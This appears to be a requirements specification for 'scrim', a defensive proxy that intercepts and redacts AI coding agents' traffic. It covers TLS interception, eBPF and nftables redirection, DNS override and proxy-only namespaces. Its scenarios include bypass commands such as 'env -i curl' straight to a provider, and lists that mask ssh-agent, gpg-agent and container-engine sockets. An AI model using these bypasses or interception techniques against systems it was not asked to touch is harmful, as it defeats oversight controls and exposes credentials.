# interception Specification

## Purpose
Interception covers every way an agent's traffic can reach scrim, so users can pick the mode that
suits them, and makes each mode fail closed wherever it can enforce that the agent cannot reach a
model provider directly.

## Requirements

### Requirement: Wrapper mode

`scrim run -- <agent> [args]` SHALL start the agent with every setting it needs (provider base URLs,
MCP registration, CA trust, identity) applied to that process only, and SHALL make no persistent
change to the user's configuration.

#### Scenario: One-off session

- **WHEN** a user runs `scrim run -- claude`
- **THEN** that session's traffic goes through scrim
- **AND** running `claude` afterwards without the wrapper leaves its configuration unchanged

### Requirement: Wrapper refuses to start an unprotected agent

`scrim run` SHALL start the agent only after scrim's data plane is ready to redact, its LLM base URL
listener and local agent API are reachable and the session token is minted, and SHALL otherwise exit
with a status of its own (125) naming the cause, without starting the agent. Only the weakening
setting `run.allow-unredacted-start` SHALL start the agent anyway, with its environment unchanged and
a warning.

#### Scenario: scrim cannot start

- **WHEN** a user runs `scrim run -- claude` and scrim cannot be started or its data plane is not ready
- **THEN** Claude Code is not started and `scrim run` exits with status 125 and the reason

#### Scenario: Weakened start

- **WHEN** `run.allow-unredacted-start` is set and scrim cannot be started
- **THEN** the agent starts without scrim's settings and `scrim run` warns that its traffic is unredacted

#### Scenario: Wrapper inside a session

- **WHEN** `scrim run` is started from inside another `scrim run` session
- **THEN** it refuses, because a session cannot mint sessions

### Requirement: Wrapper environment

`scrim run` SHALL point the provider SDKs at the LLM proxy (`ANTHROPIC_BASE_URL`, `OPENAI_BASE_URL`,
`GOOGLE_GEMINI_BASE_URL`),
point the proxy variables at the forward proxy when it runs, trust scrim's CA for the child only
through a per-session bundle, and remove inherited proxy settings that would bypass the forward
proxy. The session token SHALL never appear on a command line or in `scrim run`'s output.

#### Scenario: Inherited NO_PROXY bypass

- **WHEN** the user's environment sets `NO_PROXY=*` and scrim's forward proxy runs
- **THEN** the agent's `NO_PROXY` lists only loopback and chained local upstreams, and `scrim run` warns

#### Scenario: Print the environment

- **WHEN** a user runs `scrim run --print-env -- claude`
- **THEN** every variable, argument and file is shown, the token as a secret marker, and no session is minted

#### Scenario: git through the forward proxy

- **WHEN** git runs in a `scrim run` session and fetches from a host a credential is bound to
- **THEN** git sends the session's proxy credentials with its `CONNECT` (`GIT_HTTP_PROXY_AUTHMETHOD=basic`)
  instead of waiting for a challenge the forward proxy never sends, so its requests are identified and
  the credential is injected

### Requirement: Agent presets

`scrim run` SHALL configure each supported agent (Claude Code, Codex, OpenCode, Gemini CLI) for the
session only: scrim's base URLs, the session header where the agent can send one, and `scrim mcp`
with the session variables passed by name or by reference. A preset SHALL refuse a setting that
would send the agent around scrim, or point an unserved mode at an address where scrim refuses it,
and SHALL NOT change the agent's own configuration files.

#### Scenario: Codex session

- **WHEN** a user runs `scrim run -- codex exec "fix the test"`
- **THEN** Codex sends its Responses requests to scrim's LLM proxy, starts `scrim mcp` with the session
  token, and `~/.codex/config.toml` is unchanged

#### Scenario: Cloud provider mode not served

- **WHEN** `CLAUDE_CODE_USE_BEDROCK` is set, scrim has no `bedrock` provider route and the user runs
  `scrim run -- claude`
- **THEN** `scrim run` refuses, because Claude Code would reach Bedrock directly

#### Scenario: Cloud provider mode served

- **WHEN** `CLAUDE_CODE_USE_BEDROCK` is set, scrim has a `bedrock` provider route and the user runs
  `scrim run -- claude`
- **THEN** Claude Code sends its Bedrock requests to scrim's route with its own AWS authentication
  turned off, inherited provider keys are removed from its environment, and scrim signs each
  redacted request with the credentials it holds

#### Scenario: OpenCode session

- **WHEN** a user runs `scrim run -- opencode run "fix the test"`
- **THEN** OpenCode sends its anthropic, openai and google requests to scrim's LLM proxy with the session
  header, its other providers are disabled, it starts `scrim mcp` with the session token, and no
  OpenCode configuration file changes

#### Scenario: OpenCode provider list narrowed

- **WHEN** the user's OpenCode configuration sets `enabled_providers` to `["anthropic", "openrouter"]` and the user runs `scrim run -- opencode`
- **THEN** the session enables only `anthropic`
- **AND** when the list holds none of the providers scrim serves, `scrim run` refuses to start OpenCode

#### Scenario: OpenCode model of another provider

- **WHEN** a user runs `scrim run -- opencode run -m openrouter/some-model "fix the test"`
- **THEN** `scrim run` refuses, because OpenCode would reach that provider directly

#### Scenario: Codex with a custom model provider

- **WHEN** `~/.codex/config.toml` selects `model_provider = "azure"` and the user runs `scrim run -- codex`
- **THEN** `scrim run` warns that Codex's model requests go to that provider's base URL, not through scrim

#### Scenario: Gemini CLI session

- **WHEN** a user runs `scrim run -- gemini -p "fix the test"` with `GEMINI_API_KEY` set
- **THEN** Gemini CLI sends its Gemini API requests to scrim's LLM proxy with the session header,
  starts `scrim mcp` with the session token from the session's copy of its settings, finds its
  other files in `~/.gemini` as before, and `~/.gemini/settings.json` is unchanged
- **AND** the session token is not written to any file

#### Scenario: Gemini CLI set to Google account sign-in

- **WHEN** the user's Gemini CLI settings select `oauth-personal`, or `GOOGLE_GENAI_USE_GCA` or
  `GOOGLE_GENAI_USE_VERTEXAI` is `true`, and the user runs `scrim run -- gemini`
- **THEN** the session selects and enforces the Gemini API key, and `scrim run` says so before the
  agent starts
- **AND** when a workspace setting or a project `.env` selects Code Assist or Vertex AI again, their
  requests go to a path of scrim's LLM proxy that is not a route, and scrim forwards nothing

#### Scenario: Gemini CLI settings that cannot be read

- **WHEN** `~/.gemini/settings.json` is not a JSON object and the user runs `scrim run -- gemini`
- **THEN** `scrim run` refuses to start Gemini CLI, naming the file

### Requirement: Wrapper exports declared placeholders

`scrim run` SHALL export each declared catalog placeholder that resolves for the session as an
environment variable of the same name whose value is the placeholder, except names scrim reads as its
own settings, so commands can reference the credential without holding it.

#### Scenario: Placeholder in a command

- **WHEN** the catalog declares `SCRIM_GITHUB_TOKEN` bound to `api.github.com` and the agent runs
  `curl -H "Authorization: Bearer $SCRIM_GITHUB_TOKEN" https://api.github.com/user`
- **THEN** curl sends the placeholder and the tool proxy injects the real token toward `api.github.com`

### Requirement: Wrapper passes signals and exit status

`scrim run` SHALL forward termination and user signals to the agent, SHALL not deliver a terminal's
interrupt twice to an agent in the terminal's foreground, SHALL exit with the agent's exit status (128
plus the signal number for an agent killed by a signal), and SHALL end the session and remove its
session files when the agent exits.

#### Scenario: Agent stopped by SIGTERM

- **WHEN** `scrim run` receives SIGTERM while the agent runs
- **THEN** the agent receives SIGTERM, `scrim run` exits with status 143 and the session is revoked

### Requirement: Wrapper keeps chained proxies behind scrim

`scrim run` SHALL refuse to start a context-compression wrapper (caveman) in front of the agent, since
it would receive requests before redaction, and SHALL warn when it replaces an inherited provider base
URL, pointing the user to chaining that proxy behind scrim.

#### Scenario: caveman as the wrapped command

- **WHEN** a user runs `scrim run -- caveman claude`
- **THEN** `scrim run` refuses and explains how to chain caveman behind scrim

### Requirement: Base URL mode

scrim SHALL accept provider traffic on a local base URL that agents can be pointed at through
their own configuration or environment variables, for every supported provider API.

#### Scenario: Agent configured by base URL

- **WHEN** an agent's provider base URL is set to scrim's local address
- **THEN** its requests are redacted and forwarded

### Requirement: Forward proxy mode

scrim SHALL act as an HTTP forward proxy with TLS interception, so agents that honour proxy
environment variables reach providers through scrim without a base URL change. The only connections
it SHALL pass through uninspected are those of "Connections that cannot be intercepted are relayed
after a decision" and protocol upgrades relayed after a decision.

#### Scenario: HTTPS_PROXY set

- **WHEN** an agent with the proxy environment set connects to a provider host
- **THEN** scrim terminates TLS with its CA, redacts the request and forwards it

#### Scenario: Tool traffic on the same listener

- **WHEN** an agent with the proxy environment set connects to a host that is not a model provider,
  and scrim can intercept the connection
- **THEN** scrim terminates TLS, handles the request in the tool proxy (credential injection and
  response redaction) and never passes the connection through uninspected

### Requirement: ChatGPT hosts are provider hosts

`chatgpt.com` and `ab.chatgpt.com` SHALL be provider hosts: a connection to either through the
forward proxy, or any other host-routed mode, SHALL go through the LLM proxy, never the tool proxy.
On `chatgpt.com`, `POST .../responses` SHALL use the OpenAI Responses codec. Every other path on
both hosts SHALL be redacted as generic JSON, since its shape is not documented.

#### Scenario: Codex signed in with ChatGPT

- **WHEN** Codex with a ChatGPT login, through the forward proxy, sends `POST /backend-api/codex/responses` to `chatgpt.com` and a request to `ab.chatgpt.com`, both holding a known value
- **THEN** both reach their upstream through the LLM proxy with placeholders only

### Requirement: One snapshot version per request

The data plane SHALL build every part of a control-plane snapshot (dictionary, LLM routes, tool
proxy credentials, policy) before any is used, publish them with one atomic swap and serve each
request with exactly one snapshot version. A snapshot that fails to build SHALL be rejected with
the previous one left in force, and before the first snapshot all traffic SHALL be refused.

#### Scenario: Snapshot replaced during traffic

- **WHEN** a snapshot is applied while requests are in flight
- **THEN** each request uses either the old or the new dictionary, routes, credentials and policy, never a mix

#### Scenario: Rejected snapshot

- **WHEN** a snapshot names a provider the data plane cannot serve
- **THEN** it is rejected with a message naming the route and the snapshot in force is unchanged

#### Scenario: Before the first snapshot

- **WHEN** a request reaches the data plane before any snapshot is applied
- **THEN** it is refused as not ready and nothing reaches a provider or a tool host

### Requirement: Data plane status

The data plane's status SHALL report each listener with its kind and whether it is bound, the
snapshot version, the value count, the redaction engine, the values that are not protected and the
decision engine, and SHALL report ready only when a snapshot is in force and every listener is
bound.

#### Scenario: Listener cannot be bound

- **WHEN** a snapshot names a listener whose address is in use or whose kind is not implemented
- **THEN** status lists that listener as unbound with the reason and reports the data plane not ready

### Requirement: Transparent mode with packet filtering

scrim SHALL offer a transparent mode on Linux that redirects connections to provider hosts from
selected users or control groups to scrim, and blocks their direct connections, without any agent
configuration.

#### Scenario: Agent unaware of scrim

- **WHEN** transparent mode covers a user and an agent of that user connects to a provider directly
- **THEN** the connection is redirected to scrim and redacted

### Requirement: Transparent listener routing

The transparent mode SHALL redirect TCP ports 80 and 443 of the covered users and control groups
to a transparent listener, which SHALL route by the TLS server name (or the `Host` header of plain
HTTP): provider hosts to the LLM proxy, hosts bound to a credential or capture rule to the tool
proxy, any other host relayed untouched to that name or closed, as configured. TLS without a server
name SHALL be closed, and the covered users' unredirected and QUIC egress SHALL be rejected.

#### Scenario: Connection by address

- **WHEN** a covered agent connects to a provider's address without a server name, or with the server name of another host
- **THEN** the connection does not reach the provider: it is closed, or relayed to the host it names, never to the address it dialled

#### Scenario: Uncovered user

- **WHEN** a user that transparent mode does not cover connects to a provider
- **THEN** the connection is not redirected and not rejected

### Requirement: Transparent mode excludes scrim

The transparent rules SHALL never redirect scrim's own user or loopback destinations, so scrim's
upstream connections and local chained upstreams do not loop.

#### Scenario: No loop through scrim

- **WHEN** scrim connects to a provider or to a chained upstream on loopback while transparent mode is active
- **THEN** its connections are not redirected

### Requirement: Transparent mode with eBPF

scrim SHALL offer a Linux transparent mode that attaches connection hooks to selected cgroup v2
control groups. In a covered control group and its descendants, TCP connections to ports 80 and 443
of any address that is not loopback SHALL be redirected to scrim's transparent listener on loopback
and datagrams to port 443 SHALL be refused. Processes outside the covered control groups SHALL NOT
be affected.

#### Scenario: Wrapped agent in its own control group

- **WHEN** an agent runs in a control group covered by the eBPF mode
- **THEN** its provider connections reach scrim and direct provider connections are denied

#### Scenario: Process outside the covered control groups

- **WHEN** a process in a control group the mode does not cover connects to a provider
- **THEN** its connection is neither redirected nor denied

#### Scenario: QUIC from a covered control group

- **WHEN** a process in a covered control group sends a UDP datagram to port 443 of a provider
- **THEN** the send fails and nothing reaches the provider

### Requirement: eBPF original destination

The transparent listener SHALL read the original destination of an eBPF-redirected connection
through `SO_ORIGINAL_DST`, as after an nftables redirect. Only the eBPF programs SHALL write the
per-connection record, which SHALL be bounded and removed when the connection closes. A connection
without a record SHALL be closed.

#### Scenario: Covered agent redacted through the transparent listener

- **WHEN** an agent in a covered control group sends a provider request carrying a secret value to the provider's host name
- **THEN** the transparent listener reads the provider address as the original destination and the provider receives the request with a placeholder instead of the value

#### Scenario: Connection to the listener that was not redirected

- **WHEN** a process outside the covered control groups connects straight to the transparent listener's port, or a redirected connection's record is missing
- **THEN** the listener gets no original destination, closes the connection, and nothing reaches the provider

#### Scenario: Records go with their connections

- **WHEN** redirected connections close, whichever side closes first
- **THEN** no record of them is left

### Requirement: eBPF egress denial

Independently of the redirect, any TCP packet to port 80 or 443 or UDP packet to port 443 that
leaves a covered control group for an address that is not loopback SHALL be dropped.

#### Scenario: Packet that bypassed the redirect

- **WHEN** only the egress hook is attached and a covered process connects to port 443 of a provider
- **THEN** its packets are dropped and the connection never reaches the provider

### Requirement: eBPF loader and status

Loading the eBPF hooks SHALL require a privileged loader, and agents SHALL run unprivileged. The
hooks SHALL stay attached when scrim or the loader stops, so covered connections fail instead of
going direct. Status SHALL report a control group as active only after confirming with the kernel
that every hook the loader attached is still attached to it.

#### Scenario: scrim not listening

- **WHEN** nothing listens on the transparent listener's port and a covered process connects to a provider
- **THEN** the connection is refused and nothing reaches the provider

#### Scenario: Loader not available

- **WHEN** the eBPF mode is configured but the privileged loader is not installed or lacks rights
- **THEN** scrim refuses to report the mode as active and status names the missing privilege

#### Scenario: Attachment not confirmed

- **WHEN** status runs in a process that may not query the kernel's cgroup attachments
- **THEN** each covered control group is reported unverified, not active, and the direct egress protection is not claimed for it

#### Scenario: Control group recreated

- **WHEN** a covered control group is removed and created again under the same path after the hooks were attached
- **THEN** status reports it as not active and names the command that attaches it again

#### Scenario: Attachment made by another scrim

- **WHEN** a covered control group was attached by a scrim whose programs differ from the running binary's, or that lacked a hook this binary attaches
- **THEN** status reports it as stale (hooks present, other programs) or lost (a hook missing), not active, and `scrim doctor` names the exact command that attaches it again: `systemctl reload-or-restart scrim-ebpf` where the boot unit is installed, `scrim ebpf attach` otherwise

### Requirement: DNS override mode

scrim SHALL offer a mode in which provider host names resolve to scrim, which serves certificates
for those names from its CA, and status SHALL report that this mode does not stop connections made
by address.

#### Scenario: Name-based connection

- **WHEN** an agent resolves a provider host name under the DNS override
- **THEN** it connects to scrim and its traffic is redacted

#### Scenario: Status names the gap

- **WHEN** the DNS override is active
- **THEN** `scrim status` lists it with the note that connections made by address bypass it

### Requirement: DNS override does not loop

In DNS override mode the provider names SHALL point at an SNI listener on a loopback address, port
443, and scrim's own upstream connections SHALL NOT resolve to it: when the system resolver answers
with the SNI listener, scrim SHALL ask the upstream name servers directly.

#### Scenario: scrim reaches the provider by the overridden name

- **WHEN** scrim's upstream for a provider is named by a host the override points at scrim
- **THEN** scrim connects to the address the name servers give, not to itself

### Requirement: Kubernetes injection

In Kubernetes, pods carrying a configured label SHALL receive the provider settings, CA trust, MCP
registration and identity token automatically, and an egress policy SHALL limit them to scrim and
name resolution.

#### Scenario: Labelled agent pod

- **WHEN** a pod with the agent label starts
- **THEN** its provider traffic goes through scrim and its direct provider egress is blocked

### Requirement: Managed agent settings

scrim SHALL install managed settings for agents that support them (for example Claude Code's
managed settings with a pinned custom endpoint and allowed providers restricted to it, and Codex's
admin-enforced requirements pinning its model provider), so the agent can only use scrim's
endpoint.

#### Scenario: Managed settings installed

- **WHEN** managed settings are installed and a user tries to point the agent at the provider directly
- **THEN** the agent refuses the direct endpoint

#### Scenario: Endpoint override ignored

- **WHEN** managed settings are installed and the agent's base URL is set elsewhere in the shell, the
  user settings or the command line
- **THEN** every model request still goes to scrim's endpoint

### Requirement: Managed agent settings are kept apart and reverted

scrim SHALL leave an administrator's own managed files unchanged, SHALL record every managed
settings change in a manifest that uninstall reverts, and status and doctor SHALL report the mode
and any managed file changed since install.

#### Scenario: Administrator's file kept

- **WHEN** the agent already has an administrator's managed file that scrim cannot add to without
  editing it
- **THEN** install stops, changes nothing and prints the lines to add

#### Scenario: Managed settings uninstalled

- **WHEN** managed settings are uninstalled
- **THEN** the files scrim wrote are removed and the agent's own settings apply again

### Requirement: Hooks-only mode is reported as partial

scrim SHALL offer agent hooks that redact tool output before it enters the agent's context, and
SHALL report this mode as partial protection that does not resolve placeholders or stop direct
traffic.

#### Scenario: Status in hooks-only mode

- **WHEN** only hooks are installed
- **THEN** status reports protection as partial and lists what is not covered

### Requirement: Agent hooks redact through the data plane and fail closed

The hooks SHALL pass tool results and prompts through the data plane's redactor and guard. Where
the agent's hook API can replace a tool result, the hook SHALL replace it with the redacted result;
where it can only block, it SHALL block a result holding a known value. A prompt holding a known
value SHALL be blocked. When scrim cannot redact, the hook SHALL withhold the result and block the
prompt.

#### Scenario: Tool result redacted by the hook

- **WHEN** only hooks are installed and a tool reads a file holding a known value
- **THEN** what reaches the provider holds the placeholder and not the value

#### Scenario: Prompt with a known value

- **WHEN** a prompt holding a known value is submitted with hooks installed
- **THEN** the prompt is not sent and the user is shown the redacted prompt

#### Scenario: scrim unavailable to the hook

- **WHEN** the hook cannot reach scrim or scrim cannot redact
- **THEN** the tool result is withheld from the agent and the prompt is blocked

### Requirement: CA trust installation

scrim SHALL make its public CA certificate trusted wherever a mode needs TLS interception, scoped
to the processes that mode covers, and SHALL remove every trust change it made on uninstall.

#### Scenario: Wrapper trusts the CA for the agent only

- **WHEN** an agent is started with `scrim run`
- **THEN** the agent and the tools it starts trust scrim's CA through the session bundle
- **AND** no trust store outside the session directory is changed

#### Scenario: Modes that cover processes scrim does not start

- **WHEN** transparent or DNS mode is installed
- **THEN** the CA is also installed into the system trust store and the Java truststore

#### Scenario: Java truststores

- **WHEN** transparent or DNS mode is installed on a host with JDKs
- **THEN** a truststore the system trust tool rebuilds (Debian's ca-certificates-java, Fedora's extracted Java store) is checked to hold the CA, and every other JDK truststore found under `/usr/lib/jvm` or named with `--java-home` gets the CA imported and recorded
- **AND** uninstall removes the CA from each of them

#### Scenario: Node-based agent

- **WHEN** transparent mode is installed for a Node-based agent
- **THEN** the agent trusts scrim's certificate without manual configuration

#### Scenario: System service trusts the CA system-wide

- **WHEN** `scrim install --system` installs the system service on Debian, Ubuntu, Fedora or RHEL
- **THEN** the CA is added to the system trust store with `update-ca-certificates` or `update-ca-trust` and recorded in the install manifest
- **AND** a client that trusts only the system store connects through the forward proxy
- **AND** `scrim uninstall --system` removes it and rebuilds the store

#### Scenario: User service trusts the CA for the user

- **WHEN** `scrim install --user` installs the user service
- **THEN** the CA is trusted through `scrim ca install --user` and `scrim uninstall --user` reverts it

#### Scenario: Per-user trust installation

- **WHEN** a user runs `scrim ca install --user`
- **THEN** each change to a trust store or bundle file is shown before it is made and recorded in a manifest
- **AND** `scrim ca uninstall --user` reverts exactly the recorded changes and lists any it could not revert with the manual step

### Requirement: Local chained proxies are not intercepted

When scrim is chained to a local upstream proxy, interception SHALL exclude that upstream's local
address from proxying and redirection, so traffic does not loop.

#### Scenario: Compression proxy on localhost

- **WHEN** a chained upstream listens on a loopback address
- **THEN** scrim reaches it directly and the agent's proxy exclusions include that address

### Requirement: Enforcement fails closed

Every mode that can enforce SHALL keep the agent from reaching providers when scrim is stopped or
failing; the agent SHALL see a connection error, not a direct connection.

#### Scenario: scrim stopped in transparent mode

- **WHEN** scrim is stopped while transparent mode is active
- **THEN** the agent's provider connections fail instead of going direct

### Requirement: Doctor and status report protections

`scrim doctor` and `scrim status` SHALL report, per agent or scope, the active interception mode,
whether direct egress is blocked, CA trust state, chained upstreams, and every known gap.

#### Scenario: Mixed setup

- **WHEN** a user runs `scrim doctor` with the wrapper active and no egress enforcement
- **THEN** the report shows redaction active and direct egress not blocked, with the fix

### Requirement: Outbound connections through an upstream proxy

scrim SHALL send its own outbound connections through the upstream HTTP proxy that
`network.upstream-proxy.url` names, or when that is empty the proxy in the `HTTPS_PROXY`,
`https_proxy`, `HTTP_PROXY` or `http_proxy` it was started with. This covers the data plane's
connections to providers, chained upstreams and tool hosts and its transparent pass-through, and
the control plane's HTTP connections to stores, notifiers, audit sinks and identity endpoints.

#### Scenario: Provider request on a network that only reaches out through a proxy

- **WHEN** scrim runs with `HTTPS_PROXY=http://proxy.corp:3128` and an agent sends a model request
  carrying a secret
- **THEN** the request is redacted and checked by the guard, then sent to the provider through a
  `CONNECT` tunnel opened by that proxy
- **AND** the proxy relays only TLS ciphertext, and the provider's certificate is verified for the
  provider's name

#### Scenario: Proxy that presents its own certificate

- **WHEN** the upstream proxy terminates the tunnel with a certificate scrim does not trust for the
  destination's name
- **THEN** the connection fails and nothing of the request is sent

#### Scenario: Proxy credentials

- **WHEN** `network.upstream-proxy.username` is `scrim` and `network.upstream-proxy.password` is
  `file:/run/secrets/proxy`
- **THEN** every `CONNECT` carries those credentials
- **AND** when the proxy refuses them the request fails with an upstream error and is not retried
  directly

#### Scenario: Internal hosts skip the proxy

- **WHEN** `network.upstream-proxy.no-proxy` lists `corp.example` and a store lives at
  `vault.corp.example`
- **THEN** scrim connects to the store directly, and to providers through the proxy

#### Scenario: Proxy changed by a reload

- **WHEN** the upstream proxy or its password changes and the configuration is reloaded
- **THEN** new connections on both planes use the new proxy without a restart, and connections
  already open keep their route until they close

#### Scenario: Unsupported proxy

- **WHEN** scrim's environment sets `HTTPS_PROXY=socks5://proxy.corp:1080`
- **THEN** scrim refuses to start and names `network.upstream-proxy.url`

### Requirement: Upstream proxy keeps interception guarantees

Every proxied connection SHALL be an HTTP `CONNECT` tunnel opened only after the request passed
the redactor and the guard, with TLS to the destination inside the tunnel, verified against the
destination's name. A proxy scrim cannot use or that refuses a connection SHALL fail it, never
replace it with a direct connection.

#### Scenario: Refused tunnel

- **WHEN** the upstream proxy answers `CONNECT` with an error status
- **THEN** the request fails with an upstream error and nothing is sent directly

### Requirement: Upstream proxy exceptions

Destinations in `network.upstream-proxy.no-proxy`, in the environment's `NO_PROXY` when the proxy
came from the environment, and loopback SHALL be reached directly, with the same matching on both
planes. `network.upstream-proxy.url: direct` SHALL turn the proxy off.

#### Scenario: Direct overrides the environment

- **WHEN** scrim's environment sets `HTTPS_PROXY` and `network.upstream-proxy.url` is `direct`
- **THEN** scrim connects directly

### Requirement: Upstream proxy credentials

When the proxy needs credentials, scrim SHALL send `network.upstream-proxy.username` with the
password `network.upstream-proxy.password` references, or the user info of the environment's proxy
URL, as Basic `Proxy-Authorization` on every `CONNECT`. The password SHALL never reach a log,
error, status output or an agent's environment.

#### Scenario: Status without the password

- **WHEN** the upstream proxy has credentials and an operator runs `scrim status` or reads the daemon
  info on the admin API
- **THEN** the proxy is shown as `scheme://host:port` only

### Requirement: Wrapper chains an inherited proxy

`scrim run` SHALL set the agent's proxy variables to scrim's forward proxy whatever proxy the
user's environment names, and SHALL keep the inherited proxy as scrim's upstream proxy: a scrim
that `scrim run` starts SHALL take it from the same environment. When the scrim serving the session
already runs with a different upstream proxy, or none, `scrim run` SHALL say so before the agent
starts. The inherited proxy's credentials SHALL never reach the agent's environment or
`scrim run`'s output.

#### Scenario: Corporate HTTPS_PROXY

- **WHEN** a user with `HTTPS_PROXY=http://user:pw@proxy.corp:3128` runs `scrim run -- claude` and
  no scrim is running
- **THEN** the agent's `HTTPS_PROXY` is scrim's forward proxy, scrim's outbound connections go
  through `proxy.corp:3128` with those credentials, and no warning about the proxy is shown

#### Scenario: Running scrim without the proxy

- **WHEN** the scrim already running for the user connects directly and the user's environment
  sets `HTTPS_PROXY=http://proxy.corp:3128`
- **THEN** `scrim run` warns that the inherited proxy is not used and names
  `network.upstream-proxy.url`, without showing any credentials

### Requirement: Proxy-only agent network

With `run.network: proxy-only`, `scrim run` on Linux SHALL start the agent in a network namespace
with loopback only, inside an unprivileged user namespace, in which scrim's LLM base URL and forward
proxy are reachable at their usual addresses and no other host is. It SHALL cover Unix sockets
that act outside the session (buses, name resolvers, displays, container engines, tmux) for the
agent and SHALL refuse to start it when the namespace cannot be set up. The default SHALL be `open`.

#### Scenario: Command that ignores the proxy

- **WHEN** a command in a `proxy-only` session runs `env -i curl https://api.anthropic.com/` or dials a provider's address
- **THEN** its connection fails, while curl through `HTTPS_PROXY` and requests to the LLM base URL work and are redacted

#### Scenario: Name lookup through a host resolver

- **WHEN** a command in a `proxy-only` session looks up a name through the C library, the system bus or resolved's varlink socket
- **THEN** the lookup fails without reaching a resolver

#### Scenario: Host without user namespaces

- **WHEN** `run.network` is `proxy-only` and the host cannot create the namespace
- **THEN** `scrim run` exits with status 125 without starting the agent, and `scrim doctor` fails the `run-network` check

#### Scenario: scrim unavailable with weakened start

- **WHEN** `run.network` is `proxy-only`, `run.allow-unredacted-start` is set and scrim cannot be started
- **THEN** the agent is not started

#### Scenario: Default

- **WHEN** `run.network` is not set
- **THEN** the agent uses the host's network and `scrim doctor` notes whether `proxy-only` works on the host

### Requirement: Proxy-only masks of agents, engines and editor servers

With `run.network: proxy-only`, `scrim run` SHALL cover for the agent the well-known Unix sockets
of container engines, screen, editor servers, gvfs, the accessibility bus, the user's ssh-agent,
gpg-agent and dirmngr, and ssh `ControlMaster` sockets under `~/.ssh`, as well as the socket paths
named by the D-Bus address, container engine host and `SSH_AUTH_SOCK` variables. It SHALL list the
covered paths in `scrim run --print-env` and log them at debug level.

#### Scenario: Sockets the environment points at

- **WHEN** a `proxy-only` session starts with `SSH_AUTH_SOCK`, `DOCKER_HOST` and `DBUS_SESSION_BUS_ADDRESS` pointing at sockets that answer
- **THEN** a process in the session cannot connect to any of them, and with `run.network: open` it can

#### Scenario: Engine and agent sockets in the runtime directory

- **WHEN** a rootless podman API and gpg-agent listen in the agent's `XDG_RUNTIME_DIR`
- **THEN** a process in a `proxy-only` session cannot connect to them

#### Scenario: ssh ControlMaster socket

- **WHEN** an ssh `ControlMaster` socket exists in `~/.ssh` or a directory directly below it when the session starts
- **THEN** it is covered for the agent

### Requirement: Proxy-only keeps scrim's own sockets

The proxy-only masks SHALL NOT cover scrim's runtime directory, the session directory or the
ssh-agent socket the session uses, nor a path that holds one of them.

#### Scenario: Inherited SSH_AUTH_SOCK is scrim's

- **WHEN** the inherited `SSH_AUTH_SOCK` is scrim's ssh-agent, or a listed path lies inside scrim's runtime directory
- **THEN** it is not masked and the session keeps reaching it

### Requirement: Non-HTTP connections through the upstream proxy

The control plane's connections to the PostgreSQL state backend, Valkey, NATS, the servers behind
the database proxies and the Kubernetes API (TokenReview) SHALL go through the upstream proxy as
`CONNECT` tunnels with the proxy's credentials, unless the upstream proxy exceptions name the
destination. TLS to the server SHALL run inside the tunnel, and a refused tunnel SHALL fail.

#### Scenario: State backend behind a proxy

- **WHEN** `network.upstream-proxy.url` is `http://proxy.corp:3128` and `state.postgres.dsn` names
  `db.corp.example` with `sslmode=verify-full`
- **THEN** scrim asks the proxy for a tunnel to `db.corp.example:5432` and verifies the server's
  certificate for `db.corp.example` inside it

#### Scenario: In-cluster backend skips the proxy

- **WHEN** `network.upstream-proxy.no-proxy` lists `.svc` and `valkey.addresses` is
  `valkey.scrim.svc:6379`
- **THEN** scrim connects to Valkey directly

#### Scenario: Refused tunnel to NATS

- **WHEN** the upstream proxy answers the `CONNECT` to a NATS server with `407`
- **THEN** the connection fails and scrim does not connect to the server directly

### Requirement: Agent presets register brokered MCP servers

Each agent preset that registers `scrim mcp` SHALL register `scrim mcp bridge <name>` for every
brokered MCP server the daemon reports for the session, through the same mechanism. The entry SHALL
replace a server of the same name in the agent's own configuration for the session only, and
`scrim run` SHALL say so.

#### Scenario: Brokered server registered

- **WHEN** `mcp.servers.tix` is configured, the project's `.mcp.json` has a `tix` server and a user
  runs `scrim run -- claude`
- **THEN** Claude Code's `--mcp-config` holds `tix` as `scrim mcp bridge tix`, which takes precedence
  over the project entry, and `scrim run` says it replaced it

#### Scenario: Codex session with a brokered server

- **WHEN** `mcp.servers.tix` is configured and a user runs `scrim run -- codex exec "list my tasks"`
- **THEN** Codex gets `-c mcp_servers.tix.*` options starting `scrim mcp bridge tix`, and
  `~/.codex/config.toml` is unchanged

### Requirement: PreToolUse hook

`scrim install --hooks` SHALL install a PreToolUse hook for every tool (matcher `*`) in Claude Code
and Codex, and a BeforeTool hook in Gemini CLI, with a timeout longer than the hook's own wait. The hook SHALL answer a denied call with
the agent's deny decision and the reason, and SHALL answer an allowed call with nothing, so the
agent's own permission settings still apply; it SHALL NOT answer `allow` or `ask`.

#### Scenario: Without the hook

- **WHEN** Claude Code runs a `git push` that an ask rule matches and the hook is not installed
- **THEN** the push runs and no approval is raised

#### Scenario: Gemini CLI

- **WHEN** Gemini CLI with the BeforeTool hook calls `run_shell_command` with a `git push` a deny
  rule matches
- **THEN** the push does not run and the model gets the rule's reason

#### Scenario: Allowed call

- **WHEN** scrim's rules allow a tool call
- **THEN** the hook writes no answer and the agent applies its own permission settings

### Requirement: PreToolUse hook failure behaviour

When scrim cannot decide a call (not running, configuration not loadable, the call cannot be
redacted), the hook SHALL let the call run with a warning, or deny it when installed with
`--fail-closed`; installed with `--fail-closed` for Claude Code it SHALL also set
`onFailure: "block"`. A call still undecided when the hook's wait ends SHALL be denied.

#### Scenario: scrim not running, default

- **WHEN** the hook cannot reach scrim
- **THEN** the call runs and the user sees that it was not checked

#### Scenario: scrim not running, fail closed

- **WHEN** the hook was installed with `--fail-closed` and cannot reach scrim
- **THEN** the call is denied with the reason

#### Scenario: Approval outlives the hook

- **WHEN** an approval is still pending when the hook's wait ends
- **THEN** the call is denied

### Requirement: Wrapper picks the session's chain

`scrim run` SHALL ask for the session's chained upstream when it mints the session: `--no-chain` (or
`run.chain: none`) for none, `--chain URL` (or `run.chain: URL`) for another chain the daemon allows,
and the daemon's configured chain otherwise. It SHALL refuse to start the agent when the daemon
refuses the choice.

#### Scenario: Agent without the chain

- **WHEN** a user runs `scrim run --no-chain -- codex exec "fix the test"` on a daemon chained to
  caveman
- **THEN** Codex's identified provider requests reach the provider without passing caveman

#### Scenario: Both flags

- **WHEN** a user runs `scrim run --chain http://127.0.0.1:8787 --no-chain -- claude`
- **THEN** `scrim run` refuses with status 125

### Requirement: Wrapper gives provider keys by reference

When the daemon holds a provider credential (`proxy.credentials.<kind>`), `scrim run` SHALL give the
agent a placeholder derived from its session token, shaped like the provider's keys, in the variables
the provider's clients read that key from, and SHALL never put the credential's value in the agent's
environment or files or print the placeholder.

